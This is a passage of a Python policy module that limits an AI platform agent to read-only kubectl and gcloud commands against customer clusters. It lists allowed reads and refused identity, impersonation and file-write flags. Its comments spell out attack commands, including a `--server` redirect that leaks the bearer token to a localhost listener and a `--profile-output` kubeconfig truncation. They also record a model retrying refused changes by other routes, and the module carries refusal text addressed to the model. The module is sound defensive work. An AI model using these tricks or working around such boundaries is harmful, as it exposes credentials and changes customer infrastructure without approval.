#!/usr/bin/env python3
"""Read-only enforcement for the two CLIs that reach customer infrastructure.

The credential proxy already refuses commands that disclose or replace a
credential. It has never refused one that changes a cluster: every rule in
policy.json matches a credential pattern, so `kubectl delete ns prod` reaches
the sidecar and runs. What stopped that until now was the Platform Agent's
persona, which is not a permission boundary.

**Today this module is the only thing enforcing the read-only posture.** There
is no layer underneath it: a normalizer that misreads an argv lets the command
through, and the command runs against the customer's cluster. Every refusal
here should be read with that in mind — a false allow is not a lost redundant
check, it is the whole control.

Kubernetes impersonation is planned, not deployed (see the F10 agent permission
model; it is a later slice). Once it lands the API server will authorize each
request as the requesting *human user* rather than as the agent, and this
module becomes the second of two layers. Until then, do not weaken a rule here
on the theory that something downstream will catch it. Nothing does.

Note also that the current deployment shares one Google service account across
every agent. That is the defect impersonation is meant to fix, not a mitigation
this module can lean on.

An allowlist, which is the opposite of the choice GIT_MUTATING_SUBCOMMANDS
makes in credential_proxy.py. The asymmetry differs. Over-blocking git inside a
lease breaks a skill and someone files a bug; under-blocking kubectl against a
customer's production cluster is the thing this model exists to prevent. So git
keeps its denylist and defaults to permitting, and this defaults to refusing.

`git` and `gh` are out of scope on purpose. Writing to the artifact plane is how
the agent is meant to act -- it opens a pull request and CI applies it -- and
the git workspace lease already governs those verbs.

## Structural limitations

This module cannot cover `CLOUDSDK_AUTH_IMPERSONATE_SERVICE_ACCOUNT` environment
variable or impersonation set in the default gcloud configuration file. Both
arrive without appearing in argv and cannot be detected here. The control is
the credential proxy owning `CLOUDSDK_CONFIG` and the process environment.
This is a gate on argv, not the impersonation boundary.
"""

from __future__ import annotations

import difflib
import re
from dataclasses import dataclass


@dataclass(frozen=True)
class Decision:
    allowed: bool
    rule_id: str
    message: str
    verb_tuple: tuple[str, ...] | None = None  # Resolved kubectl/gcloud verb path, safe to log
    offending_flag: str | None = None  # Flag name (before =) that triggered refusal, safe to log


_ALLOWED = Decision(allowed=True, rule_id="", message="")

# Appended to the categorical refusals. A refusal that only says what was
# wrong with this argv reads as an error to correct, and a model reading it
# that way reasonably tries the same action through another verb, another
# tool, or another identity (#1945). Two spellings because the refusals come
# in two shapes: an action refusal means a state change is off-limits, while
# a flag refusal leaves re-running without the flag as the legitimate retry,
# and only the flag's effect is off-limits -- when that retry would be
# allowed. When it would not, the flag notice is not used at all (see
# _STILL_REFUSED and _flag_refusal, #2979). Every claim is conditional on
# purpose. The read-only fallbacks also fire on unlisted reads -- `kubectl
# help delete`, `gcloud topic formats`, `cluster-info dump` -- where the
# permitted outcome is an allowed spelling (`--help` where an escape exists,
# the granular reads a dump decomposes into) or a report, and an
# unconditional "never retry however spelled" forbade exactly those
# permitted retries -- confirmed by executing this module during the pre-PR
# adversarial passes, not by observing a model. Likewise the flag notice
# blesses whatever this policy allows rather than naming routes, because the
# sanctioned route often exists but differs per flag: `get-credentials` then
# `--context` is the answer to a refused `--server`, and no fixed sentence
# could name every such route.
# The generic unreadable-command refusal, the asset-search type refusal, and
# the recommender/insight type refusals carry neither notice, on purpose:
# re-running with a spelling this module accepts is the legitimate outcome
# there, and calling that a boundary would stop retries the policy permits. The unreadable refusal's refused-retry
# variant (#2979) carries the action notice, through the read-only refusal it
# quotes, because there no spelling would be allowed.
_ACTION_BOUNDARY_NOTICE = (
    "This is a permission boundary, not an error to work around: if this "
    "command would change cluster or cloud state, that change is refused "
    "however it is attempted, so do not retry it through another command, "
    "tool, flag, or identity. If it only reads, use a spelling this policy "
    "allows or report the gap instead of working around it."
)
_FLAG_BOUNDARY_NOTICE = (
    "This is a permission boundary, not an error to work around: the "
    "command may be retried without the flag, but what the flag itself does "
    "is withheld, so do not look for another way to do it. Anything this "
    "policy allows is not a workaround."
)

# Replaces the removal hint and _FLAG_BOUNDARY_NOTICE when the command would
# still be a refused write with the flag removed. The flag notice invites a
# retry without the flag, and a model takes the invitation literally: told to
# drop `--binauthz-evaluation-mode` from `gcloud container clusters update`, it
# dropped it and ran the bare update, which is refused as a write regardless
# (#2979). So the invitation is made only when the remainder would be allowed,
# and otherwise the refusal says the command itself is the boundary.
_STILL_REFUSED = "Without that flag the command is still refused, so do not retry it with the flag removed."
# The gcloud unreadable refusal's lead when the retry it would invite is
# refused too. Also how a reading's decision is recognised as that variant,
# so the variant needs no verb_tuple to mark it.
_UNREADABLE_WRITE_LEAD = (
    "gcloud used a flag whose arity is unknown to this module, but the "
    "command is refused whatever that flag is."
)
_KUBECTL_READ_ONLY_MESSAGE = (
    "Agents hold read-only access to Kubernetes. Propose this change "
    "as a pull request instead. "
    + _ACTION_BOUNDARY_NOTICE
)
_GCLOUD_READ_ONLY_MESSAGE = (
    "Agents hold read-only access to Google Cloud. Propose this "
    "change as a pull request instead. If this is a read the "
    "product runs on its own, it is missing from "
    "GCLOUD_READ_COMMANDS in command_policy.py -- report it "
    "rather than working around it. "
    + _ACTION_BOUNDARY_NOTICE
)
# A refusal of a near-misspelling names the admitted read it resembles: live
# runs typed `rollout-sequences` for `rolloutsequences` and read the refusal
# as a missing permission. The hint fires only when the typed path ends in
# the admitted read's own verb (a write never gets one) and its one
# misspelt word resembles the read's at least this closely.
_NEAREST_READ_CUTOFF = 0.75
_NEAREST_READ_HINT = " The nearest admitted read is `gcloud {command}`."

# Only these two reach a cluster or a cloud project. Everything else the proxy
# executes is governed elsewhere.
_GOVERNED_TOOLS = frozenset({"kubectl", "gcloud"})
# kubectl spellings that render or read a manifest without touching the cluster.
# The policy refuses them like any unlisted verb (the dry-run carve-out was never
# made, see above); ``local_render`` tells the refusal's readers that nothing was
# attempted against the cluster, so the agent's runtime does not count it as a
# refused change. ``--dry-run=server`` and ``--dry-run=none`` are not renders;
# a help flag is (the verb's usage text, nothing attempted).
_LOCAL_RENDER_FLAGS = frozenset({"--local", "--list"})
# kubectl's ``--dry-run`` strategy reaches the server for ``none``, ``server`` and
# the ParseBool false spellings (``0``, ``f``, ``false``, case-folded); ``client``,
# the bare flag's ``unchanged``, the true spellings, an empty or unknown value all
# end on the client (a render, or an error before any request).
_DRY_RUN_WRITE_VALUES = frozenset({"none", "server", "false", "f", "0"})
_HELP_FLAGS = frozenset({"-h", "--help"})
# pflag's true spellings for a boolean flag given a value (``--local=true``), and the bare flag.
_BOOLEAN_TRUE_SPELLINGS = frozenset({"", "true", "t", "1"})
_LOCAL_RENDER_SUBCOMMAND = "view-last-applied"

# How kubectl spells a long flag, and the one alias it reads in a flag's name.
# kubectl installs `WordSepNormalizeFunc` (k8s.io/component-base/cli/flag) on
# the flag set of every command (`SetGlobalNormalizationFunc`, in
# k8s.io/component-base/cli/run.go and k8s.io/kubectl/pkg/cmd), and pflag puts
# each long name through it before it looks the flag up, so `--cache_dir` is
# `--cache-dir` to kubectl: global flags and a command's own, before the verb
# and after it, with the value attached or in the next element. A shorthand is
# one character and has no alias. gcloud has no such alias (argparse answers
# `unrecognized arguments`), so its names are read as written.
_LONG_FLAG_PREFIX = "--"
_FLAG_VALUE_SEPARATOR = "="
_FLAG_WORD_SEPARATOR = "-"
_FLAG_WORD_SEPARATOR_ALIAS = "_"

# Verb sequences that only read. Tuples rather than bare strings so a verb whose
# effect depends on its subcommand can say which subcommand it meant: `rollout
# status` reports on a rollout, `rollout restart` reschedules every pod behind
# a Deployment.
#
# `diff` is absent deliberately. It is non-mutating, but it works by issuing a
# server-side dry-run write, so it needs write RBAC to succeed at all. Allowing
# it under a read-only grant would buy a confusing failure rather than a
# capability. `apply --dry-run=server` is absent for the same reason, and for
# one more: kubectl resolves a repeated flag last-wins, so admitting `apply`
# on the strength of one `--dry-run=` token means parsing every apply flag's
# arity correctly forever -- one boolean flag misread as value-taking and a
# trailing `--dry-run=none` becomes a real write through the carve-out.
#
# `config view` is absent deliberately, and this one is a disclosure rather than
# a mutation. `kubectl config view` prints `token: REDACTED`, but
# `kubectl config view --flatten` prints the token itself, and inlines
# `client-key-data` for certificate users -- verified on v1.36.3. The verb is
# the whole subtree here: refusing `config view` outright is self-contained,
# whereas teaching the credential denylist about `--flatten` means editing a
# regex that lives in the Go operator. `current-context` and `get-contexts`
# stay, which is what the agent actually needs.
KUBECTL_READ_VERBS: frozenset[tuple[str, ...]] = frozenset(
    {
        ("api-resources",),
        ("api-versions",),
        ("cluster-info",),
        ("describe",),
        ("events",),
        ("explain",),
        ("get",),
        ("logs",),
        ("top",),
        ("version",),
        ("wait",),
        ("auth", "can-i"),
        ("auth", "whoami"),
        ("config", "current-context"),
        ("config", "get-contexts"),
        ("rollout", "history"),
        ("rollout", "status"),
    }
)

# Two-word forms that are refused even though their first word is allowed on its
# own. A single-word read verb lets any word follow it -- `("cluster-info",)` is
# in KUBECTL_READ_VERBS and `evaluate` falls back to `verb[:1]`, so
# `cluster-info dump` inherits the allowance. It should not:
# `kubectl cluster-info dump --output-directory=DIR` writes a tree of files at
# any path the agent names, inside the credential sidecar.
#
# This is the inverse of how `rollout` is handled. `("rollout",)` is not listed,
# so `rollout status` has to be spelled out and `rollout restart` is refused by
# default. `cluster-info` has to stay allowed on its own, so the exception is
# spelled out instead. Checked before the allowlist in `evaluate`, by
# `_kubectl_refused_subcommand`: a flag between the two words stops the verb
# walk at the first, so a pair here is refused when any reading of the words
# after that flag could form it.
KUBECTL_REFUSED_SUBCOMMANDS: frozenset[tuple[str, ...]] = frozenset(
    {
        ("cluster-info", "dump"),
    }
)

# kubectl's global options that consume the following argument. This is
# enumerated exhaustively (via `kubectl options` on v1.38.0) rather than
# enumerating unknowns: the next release adds a new flag, and under an allowlist
# that would cause a silent bypass nobody sees. Under this denylist of
# value-taking flags, an unknown flag that takes a value becomes unreadable --
# someone reports it, and we update this set. The image builds report it first:
# deploy/sandbox/check_kubectl_global_flags.py runs `kubectl options` on the
# installed binary and fails the build for a global flag that is in none of
# this set, _KUBECTL_BOOLEAN_FLAGS and _IMPERSONATION_FLAGS, or in the wrong one.
#
# Membership here means "we know this flag's arity", not "this flag is
# permitted". Several of these are refused outright by _KUBECTL_IDENTITY_FLAGS
# and _KUBECTL_FILE_WRITE_FLAGS below, and they stay listed here so that the
# parser still consumes their values correctly -- an argv that is going to be
# refused should still be *read* correctly, so the refusal names the right flag
# and the logs are not misleading. This is the same separation
# _GCLOUD_FLAGS_WITH_VALUE and _GCLOUD_IDENTITY_FLAGS already make.
_KUBECTL_FLAGS_WITH_VALUE = frozenset(
    {
        "-n", "--namespace", "--context", "--cluster", "--kubeconfig",
        "-s", "--server", "--user", "--token", "--request-timeout",
        "--cache-dir", "--certificate-authority", "--client-certificate",
        "--client-key", "--tls-server-name", "--username", "--password",
        "--kuberc", "--profile", "--profile-output", "--log-flush-frequency",
        "-v", "--v", "--vmodule", "--proxy-url",
    }
)

# kubectl's boolean global flags. An unrecognized flag (whether boolean or
# value-taking) is treated as making the verb unreadable, which refuses the
# command. This is the inverse of the allowlist for verbs: we enumerate what we
# know, and anything else is assumed to be a hostile or novel flag that could
# hide a verb.
_KUBECTL_BOOLEAN_FLAGS = frozenset(
    {
        "-h", "--help",
        "--insecure-skip-tls-verify", "--disable-compression",
        "--match-server-version", "--warnings-as-errors",
    }
)

# Impersonation and identity-changing flags belong to the broker, not the caller.
# An agent that supplies its own principal chooses its own identity, which inverts
# the model, so these are refused before the verb is even read. Checked by exact
# membership on the flag name (before the `=` separator) so both `--flag=value`
# and `--flag value` forms are caught.
#
# kubectl impersonation flags:
_IMPERSONATION_FLAGS = frozenset(
    {"--as", "--as-group", "--as-uid", "--as-user-extra", "--impersonate-service-account"}
)

# gcloud identity-changing flags (in addition to --impersonate-service-account above):
# - --access-token-file: authenticates with the file's contents instead of the
#   active account (agent controls the filesystem, so this is caller-supplied
#   credentials through a different door)
# - --configuration: names a gcloud config file which can carry impersonate settings
# - --account: selects a different already-credentialed principal
# - --credential-file-override, --authorization-token-file, --authority-selector:
#   undocumented flags from calliope/cli.py. credential-file-override takes a
#   service-account key file (refreshable credentials, strictly worse than short-lived
#   tokens). Listed here despite being undocumented so that future arity edits
#   don't accidentally grant them.
_GCLOUD_IDENTITY_FLAGS = frozenset(
    {
        "--access-token-file", "--configuration", "--account",
        "--credential-file-override", "--authorization-token-file", "--authority-selector",
    }
)

# kubectl's equivalents of _GCLOUD_IDENTITY_FLAGS, and the reason this set
# exists at all: for five review rounds gcloud refused caller-supplied identity
# while every kubectl flag that does the same thing sat on the allow side,
# because it was listed for its arity and nothing read that list as a grant.
#
# Two distinct capabilities are refused here, and both are identity in the sense
# that matters -- who we authenticate as, or who receives the credential.
#
# 1. Supplying a principal. --token, --username/--password,
#    --client-certificate/--client-key and --user all authenticate as somebody
#    the broker did not choose. --user names a kubeconfig user entry, which is
#    only as trustworthy as the kubeconfig; the proxy regenerates that file, but
#    the flag should not be the thing that decision rests on.
#
# 2. Redirecting the credential. `kubectl get pods --server=https://127.0.0.1:8443
#    --insecure-skip-tls-verify` was verified on v1.36.3 to hand the bearer token
#    to a listener on that address -- static tokens and exec-plugin credentials
#    alike. The agent container and this sidecar share a network namespace, so
#    the attacker's listener is a localhost port and no egress is involved.
#    Nothing downstream catches this: the request never reaches a Kubernetes API
#    server, so there is no authorizer to fail closed. --certificate-authority
#    and --tls-server-name are here for the same reason -- they are how a
#    redirected --server is made to look legitimate to TLS.
#
#    --proxy-url (a global flag since kubectl 1.37) is here for the same
#    reason as --server: kubectl sends each API request, with its credential,
#    through the proxy the flag names.
#
# --kuberc is a member so that removing the dedicated check below still leaves
# it refused. See _kubectl_has_kuberc.
#
# Deliberately *not* here:
# - --kubeconfig, because credential_proxy.py reroutes it (see
#   CommandExecutor._reroute_kubeconfig_flags): the path the agent names is
#   replaced with a file the proxy generated, so the flag cannot select an
#   agent-authored document. Refusing it would break the Cluster Agent pin.
# - --context and --cluster, because they select an entry *within* that
#   proxy-generated kubeconfig. Every server URL and user in it was written by
#   `gcloud container clusters get-credentials`, not by the agent. If the
#   rerouting in credential_proxy.py is ever removed, both belong in this set.
_KUBECTL_IDENTITY_FLAGS = frozenset(
    {
        "-s", "--server",
        "--token", "--user", "--username", "--password",
        "--client-certificate", "--client-key",
        "--certificate-authority", "--tls-server-name",
        "--insecure-skip-tls-verify", "--proxy-url",
        "--kuberc",
    }
)

# kubectl global flags that write to a path the agent chooses. None of them
# change identity; they are refused because this process runs in the credential
# sidecar, with the sidecar's filesystem.
#
# `kubectl get pods --profile=cpu --profile-output=/opt/data/state/kubeconfigs/gke_p_l_c.yaml`
# truncates that file to zero bytes, verified on v1.36.3, and it does so even
# when the command itself fails -- the profile file is created before the API
# call. That path is a proxy-managed kubeconfig, so the primitive is arbitrary
# file truncation inside the trusted container. --cache-dir is milder but the
# same shape: it creates directories and writes discovery and HTTP cache files
# under any path given.
#
# --output-directory is the odd one out: it belongs to `cluster-info dump`
# rather than to kubectl globally, and it is here because it is the only guard
# on that command that does not depend on the verb parse succeeding. Cobra's
# stripFlags finds `dump` whatever sits between the two words, but phase 2 of
# _kubectl_verb_and_flag stops at the first flag it does not know, so
# `kubectl cluster-info --output-directory=/tmp/x dump` reads as the bare,
# allowed `cluster-info` -- and it was verified to write the full dump tree on
# v1.36.3. Making the walk skip over intervening flags to find an *allowed*
# pair would reopen the hole phase 2 exists to close, so the flag is refused
# directly. This check runs before the verb is parsed, so it holds in any argv
# order. `("cluster-info", "dump")` stays in KUBECTL_REFUSED_SUBCOMMANDS as the
# second of the two guards, and that one reads past a flag as well, toward
# refusal only (`_kubectl_refused_subcommand`): the other flags `dump` takes
# (`--output=json`, `--namespaces x`) hid the second word the same way.
#
# Deliberately not added to _KUBECTL_FLAGS_WITH_VALUE: that table is for
# kubectl's *global* flags, and teaching the parser to consume the value of a
# command-specific flag is how an unknown flag gets to swallow a subcommand.
# The refusal above makes its arity moot.
_KUBECTL_FILE_WRITE_FLAGS = frozenset(
    {
        "--profile", "--profile-output", "--cache-dir", "--output-directory",
    }
)

# gcloud's grammar is `gcloud GROUP... VERB [POSITIONAL...]`, so the verb is
# neither first nor last: `gcloud container clusters get-credentials prod` ends
# in a cluster name. Finding it by position would mean encoding gcloud's whole
# command tree, so the allowed paths are listed instead and everything else is
# refused, bar a `--help`/`-h` read, which `_gcloud_asks_for_help` below admits
# on every surface except the four `_NO_HELP_ESCAPE_SURFACES` names. The list
# is meant to grow, and growing it should be a reviewable act
# rather than a regex someone widens in a hurry.
GCLOUD_READ_COMMANDS: frozenset[tuple[str, ...]] = frozenset(
    {
        # Image metadata read; gke-app-onboarding reads a digest with it
        # before proposing a manifest. `images delete` shares three of the
        # four words and stays refused -- the tests hold the door.
        ("artifacts", "docker", "images", "describe"),
        # Artifact Registry repository reads. No shipped SOP names them yet;
        # they are what a registry-hygiene check needs to see a repository's
        # `sizeBytes`, `cleanupPolicies`, `cleanupPolicyDryRun` and `mode`,
        # which `images describe` above (per-image) cannot supply without one
        # call per version. `describe` is here for the same reason `compute
        # disks describe` is: refusing the object-scoped read while allowing
        # the project-wide list forces the broader one. Both are pure reads;
        # `repositories create`, `delete` and `set-cleanup-policies` -- the
        # write such a check would propose for a human -- stay refused, and
        # the tests assert it.
        ("artifacts", "repositories", "describe"),
        ("artifacts", "repositories", "list"),
        ("auth", "list"),
        ("config", "get"),
        ("config", "get-value"),
        ("config", "list"),
        # `beta` is a word like any other here, so a beta path has to be
        # listed on its own -- the GA entry above it grants nothing. These
        # are the stockout SOP's capacity forecast; the data has no GA
        # spelling yet.
        ("beta", "compute", "advice", "calendar-mode"),
        ("beta", "compute", "advice", "capacity"),
        ("beta", "compute", "advice", "capacity-history"),
        # Metrics Scope read: how the Cluster Agent reconcile resolves a
        # spec.scope.metricsScopes entry to the projects that scope monitors, one
        # call per scope (docs/designs/multi-project-scope.md §10 step 3). The
        # verb exists only on the beta and alpha tracks (GA gcloud rejects
        # `monitoring metrics-scopes` outright as of 586.0.0, the release the
        # credential proxy image carried when this was written; a GA promotion
        # is a later entry here, not a change to this one, because
        # the reconcile spells the call with `beta`), so it is spelled with the track word
        # like the `beta compute advice` entries above, and for the same reason:
        # the allowlist matches the words as typed, so this admits the beta
        # spelling the reconcile uses and neither the GA nor the alpha one. A
        # pure read; `beta monitoring metrics-scopes create` and `delete`, which
        # link and unlink a monitored project, stay refused, and the tests hold
        # that door.
        ("beta", "monitoring", "metrics-scopes", "describe"),
        # Cloud Monitoring alert policy reads: whether a policy exists, is
        # enabled, and which notification channels it names. Without them a
        # Cluster Agent asked about alert status can report only in-cluster
        # substitutes (GMP replica counts, Warning events), after a refused
        # turn. roles/monitoring.viewer already grants alertPolicies.list and
        # .get; this table was the only block. gcloud has the group on all
        # three tracks, and the allowlist matches the track word as typed, so
        # each spelling is its own entry: the imported gke-alert-configuration
        # skill spells the call with `alpha`, and imported skills are not
        # edited here. The six are kept together, out of alphabetical order,
        # so this reason covers all of them. Output is condition filters,
        # thresholds, documentation text, user labels, channel resource names
        # and the mutatedBy principals, which `projects get-iam-policy` already
        # shows. It carries no credentials. The writes one word away
        # (`create`, `update`, `delete`, `migrate`, `conditions ...`) stay
        # refused, and so does `monitoring channels`: a channel label can hold
        # a webhook URL with a token in it. The tests hold both doors.
        ("alpha", "monitoring", "policies", "describe"),
        ("alpha", "monitoring", "policies", "list"),
        ("beta", "monitoring", "policies", "describe"),
        ("beta", "monitoring", "policies", "list"),
        ("monitoring", "policies", "describe"),
        ("monitoring", "policies", "list"),
        # Per-family CPU quota limits for the machine families `compute
        # regions describe` does not list (N4, C4, N4D, C4D and the other
        # newer ones report no `<FAMILY>_CPUS` metric there): the Service
        # Usage consumer quota read of `compute.googleapis.com/cpus_per_vm_family`,
        # one limit per region and `vm_family`. Limits only, no usage. Service
        # Usage rather than Cloud Quotas (`beta quotas info describe`, the same
        # limits): this read runs on serviceusage.quotas.get, which
        # roles/compute.viewer and roles/serviceusage.serviceUsageConsumer in
        # the default role list already carry, on an API every project has on;
        # Cloud Quotas needs cloudquotas.quotas.get, which no default role
        # carries, and cloudquotas.googleapis.com enabled in the calling
        # project. gcloud has the verb on the alpha track only. The writes one
        # word away (`alpha services quota update` and `delete`, which set a
        # consumer override, and `quotas preferences create`) stay refused, and
        # the tests hold that door.
        ("alpha", "services", "quota", "list"),
        # Budget reads for the cost skills. list only: budgets are written
        # by humans, and `billing accounts list` is deliberately absent --
        # the skills take the account id from configuration, not discovery.
        ("billing", "budgets", "list"),
        ("compute", "addresses", "describe"),
        ("compute", "addresses", "list"),
        ("compute", "backend-services", "list"),
        ("compute", "disks", "describe"),
        ("compute", "disks", "list"),
        # The read side of the firewall rules the networking SOP's Red Lines
        # forbid modifying, and list/describe is all that is granted. A live
        # install refused both under gcp.read-only while the model investigated
        # the fabric (#1126). A rule's `sourceRanges`, `allowed` and
        # `direction` have no other surface, so a world-open-ingress check --
        # the networking SOP does not carry one yet -- has no data without
        # `list`. Pure reads; the writes one word away (`firewall-rules
        # create`, `update`, `delete`) stay refused and the tests assert it.
        ("compute", "firewall-rules", "describe"),
        ("compute", "firewall-rules", "list"),
        ("compute", "forwarding-rules", "describe"),
        ("compute", "forwarding-rules", "list"),
        # The daily `gce-compute-fleet-audit` cron runs
        # skills/gce-compute-fleet-audit/scripts/compute_fleet_audit.py, and
        # neither read it opens with was in this set. `instances list` is the
        # first call the collector makes against a project, and it early-returns
        # the whole target when that read fails -- so the gate, not
        # the fleet, decided the answer, and both of the stream's checks
        # (gce-startup-script-status and orphaned-snapshots) reported nothing
        # gathered from a project whose disks and snapshots were readable all
        # along. `get-serial-port-output` is the read behind
        # governance/gce_compute_fleet_sop.md 2.1 (gce-startup-script-status):
        # it is how the collector distinguishes an instance whose startup
        # script exited non-zero from one that is healthy, and without it that
        # check has no data source at all. Both are pure reads. The writes one
        # word away -- `instances create`, `delete`, `reset`, `add-metadata` --
        # stay refused, including the `instances reset` the stream emits as a
        # *proposed* remediation, and the tests assert it.
        # `instances describe` is the object-scoped counterpart of the
        # `disks describe` and `forwarding-rules describe` already in this set,
        # and the read behind the judgment SOP 2.1 hands back: a candidate
        # tagged `needs_triage: gke-managed-node` asks whether one instance is
        # a Google-managed node or an operator-owned VM, a question about that
        # instance's metadata keys and labels. Refusing it while the
        # project-wide `instances list` beside it returns the same fields for
        # every instance at once forces the broader read, not the narrower
        # one. Pure read; the mutations one word away stay refused and the
        # tests assert it.
        ("compute", "instances", "describe"),
        ("compute", "instances", "get-serial-port-output"),
        ("compute", "instances", "list"),
        # The same SOP's other reads. 2.2 (mig-convergence-stalled) reads
        # `instance-groups managed list`, whose `currentActions` counters are
        # the whole condition; `describe` is the one-group read behind its
        # `needs_triage: gke-managed-mig` judgment. 2.4 (sole-tenant-headroom) spells
        # `sole-tenancy node-groups list`, and `list-nodes` is the only surface
        # carrying the per-node `totalResources`/`consumedResources` a headroom
        # ratio needs. Reads, all four; the resizes and deletes one word away
        # (`instance-groups managed resize`, `delete`, `rolling-action
        # restart`, `sole-tenancy node-groups add-nodes`) stay refused, and the
        # tests assert it.
        ("compute", "instance-groups", "managed", "describe"),
        ("compute", "instance-groups", "managed", "list"),
        # The networking SOP's 2.9 (firewall-orphaned-cluster-rule) blind
        # spot: a managed instance group scaled to zero whose template carries
        # a dead cluster's node tag. The collector's excerpt names
        # `instance-templates list --filter=properties.tags.items=<tag>` as
        # the read that checks it before the rule is deleted. A template's
        # `properties.metadata` (`startup-script`, `ssh-keys`, a GKE node
        # pool's `kube-env`) is handled like `instances list`'s: the read is on
        # instance_metadata.METADATA_READS, so the broker runs it with its own
        # JSON projection (name, creation time, machine type, tags and the
        # metadata keys), replaces every metadata value in the answer, and
        # refuses `--sort-by`, `--flatten` and any `--filter` but a test of the
        # template's network tags. roles/compute.viewer already grants
        # compute.instanceTemplates.list to the install's identity. `list`
        # only: no SOP names a single-template `describe`, which stays refused
        # with `create` and `delete`, and the tests assert it.
        ("compute", "instance-templates", "list"),
        # Per-instance status (`instanceStatus`, `currentAction`) for the TPU
        # `vm-repair-stuck` and `slice-mig-stuck-updating` skills (#6971).
        ("compute", "instance-groups", "managed", "list-instances"),
        ("compute", "sole-tenancy", "node-groups", "list"),
        ("compute", "sole-tenancy", "node-groups", "list-nodes"),
        # The daily `gcp-networking-fabric-audit` cron executes
        # governance/gcp_networking_fabric_sop.md exactly, and the networks,
        # routers and security-policies entries were derived from the command
        # spellings that SOP carries. A SOP spelling assumes its arguments are
        # already bound, so a leaf read listed on its own can be unreachable:
        # `routers get-nat-mapping-info $ROUTER` was listed while `routers
        # list`, the only way to bind $ROUTER, was not, and the audit's one
        # critical NAT check never ran (#1126). Grant a discovery read
        # alongside every leaf read that needs one; `networks describe` and
        # `routers describe` are the detail reads behind the two lists.
        # `compute project-info describe` is the stockout SOP's quota
        # remediation read and the GCE compute collector's §2.1 read of the
        # project's common metadata. The writes one word away (networks create,
        # routers create, firewall-rules create, security-policies create,
        # project-info add-metadata) stay refused, and the tests assert it.
        ("compute", "networks", "describe"),
        ("compute", "networks", "list"),
        ("compute", "networks", "subnets", "describe"),
        ("compute", "networks", "subnets", "list"),
        ("compute", "networks", "subnets", "list-usable"),
        ("compute", "project-info", "describe"),
        ("compute", "routers", "describe"),
        ("compute", "routers", "get-nat-mapping-info"),
        # `routers get-status` carries result.natStatus[].autoAllocatedNatIps
        # and numVmEndpointsWithNatMappings, which neither `routers list` nor
        # `get-nat-mapping-info`, the other two reads of the networking SOP's
        # 2.2 (cloud-nat-exhaustion), returns, so a NAT-IP exhaustion read has
        # no other source. A pure read; `routers create`/`update`/`delete`/
        # `add-interface` stay refused, and the tests assert it.
        ("compute", "routers", "get-status"),
        ("compute", "routers", "list"),
        ("compute", "security-policies", "list"),
        # Shared VPC association read: how the Cluster Agent reconcile resolves a
        # spec.scope.sharedVpcHosts entry to the service projects attached to the
        # host, one call per host (docs/designs/multi-project-scope.md §10 step
        # 3). Compute API projects.getXpnResources, a pure read; `shared-vpc
        # enable` and `disable`, and `associated-projects add` and `remove` --
        # the writes that attach and detach a service project -- stay refused,
        # and the tests hold that door.
        ("compute", "shared-vpc", "list-associated-resources"),
        # The daily `stockout-prevention` cron reads these three and nothing
        # else can stand in for them: reservations list is the committed
        # capacity, regions describe is the quota headroom, machine-types
        # list is what the region can actually place. Missing, the job runs,
        # reports, and silently skips most of its fifteen checks -- a clean
        # capacity report the agent never gathered is worse than a failed one.
        ("compute", "machine-types", "list"),
        ("compute", "regions", "describe"),
        ("compute", "regions", "list"),
        # Specific reservation slot count (`count` vs `inUseCount`) for the
        # `tpu-reservation-stockout` skill (#6971).
        ("compute", "reservations", "describe"),
        ("compute", "reservations", "list"),
        ("compute", "snapshots", "describe"),
        ("compute", "snapshots", "list"),
        ("compute", "target-pools", "list"),
        ("container", "ai", "profiles", "list"),
        # A `create` verb on the read list, so it needs its argument. It
        # renders Kubernetes YAML and mutates nothing in the cloud -- gcloud's
        # own help calls it "generate ready-to-deploy Kubernetes manifests" --
        # and it is the documented next step after `profiles list` in four
        # shipped skills (gke-inference, gke-manifest-generation,
        # gke-cluster-creation, gke-basics' cli-reference), with no MCP
        # equivalent to fall back to. Refusing it let a skill discover a
        # profile and then not generate the manifest it exists to produce.
        # What is NOT granted is its file write: --output-path is refused
        # below, so the manifest comes back on stdout.
        ("container", "ai", "profiles", "manifests", "create"),
        ("container", "ai", "profiles", "models", "list"),
        # Cloud Asset Inventory search: how the Cluster Agent reconcile resolves a
        # folder or organisation in spec.scope to the GKE clusters beneath it, one
        # call per container (docs/designs/multi-project-scope.md §4). A pure read
        # of the asset index; `asset export`, `feeds` and `saved-queries` writes
        # stay refused, and the tests hold that door.
        ("asset", "search-all-resources"),
        ("container", "clusters", "describe"),
        ("container", "clusters", "list"),
        # Writes a kubeconfig in the sidecar and nothing in the cloud. It is
        # also how a Cluster Agent points itself at its target cluster, so
        # refusing it would break the read path this module is protecting.
        ("container", "clusters", "get-credentials"),
        # Fleet rollout sequencing, the reads the readiness report's
        # rollout-sequence precheck (fleet-upgrade-verification's
        # readiness_rules/rollout_sequence_precheck.py) and the upgrade SOP's
        # stage check make: a host project's RolloutSequences, one of them, and
        # the Rollouts under them. Pure reads of the GKE Hub API; the writes
        # that drive a train -- `rolloutsequences create`, `upgrade` and
        # `delete`, `rollouts pause`, `resume`, `cancel`,
        # `force-complete-stage` and `delete` -- stay refused, and the tests
        # hold that door.
        ("container", "fleet", "rolloutsequences", "describe"),
        ("container", "fleet", "rolloutsequences", "list"),
        ("container", "fleet", "rollouts", "list"),
        ("container", "get-server-config"),
        ("container", "node-pools", "describe"),
        ("container", "node-pools", "list"),
        ("container", "operations", "list"),
        ("info",),
        ("logging", "read"),
        ("projects", "describe"),
        ("projects", "get-iam-policy"),
        ("projects", "list"),
        # Cloud Recommender reads: cost audit corroboration (`recommendations list`)
        # and GKE upgrade-readiness DiagnosisInsight evidence (`insights list`).
        # Both are pure reads held to `RECOMMENDER_ALLOWED_RECOMMENDERS` and
        # `RECOMMENDER_ALLOWED_INSIGHT_TYPES` below; mutations (`mark-claimed`,
        # `mark-succeeded`, `mark-failed`, `mark-dismissed`, `mark-accepted`,
        # config updates) and all other recommender/insight types stay refused,
        # and the tests hold that door.
        ("recommender", "insights", "list"),
        ("recommender", "recommendations", "list"),
        ("version",),
    }
)

# Derived, not hand-written: a new entry longer than every current one must
# extend the prefix scan in _gcloud_is_read_only, and a constant maintained by
# hand would silently make that entry unreachable.
_LONGEST_GCLOUD_COMMAND = max(len(command) for command in GCLOUD_READ_COMMANDS)

# gcloud flags that consume the following argument. Without these,
# `gcloud --project my-proj container clusters list` reads `my-proj` as the
# first word of the command path and matches nothing. This is enumerated from
# gcloud help, so new flags in future releases that take values will not be
# recognized and will cause a refusal (fail-closed). An unknown flag means the
# command is unreadable and is refused.
_GCLOUD_FLAGS_WITH_VALUE = frozenset(
    {
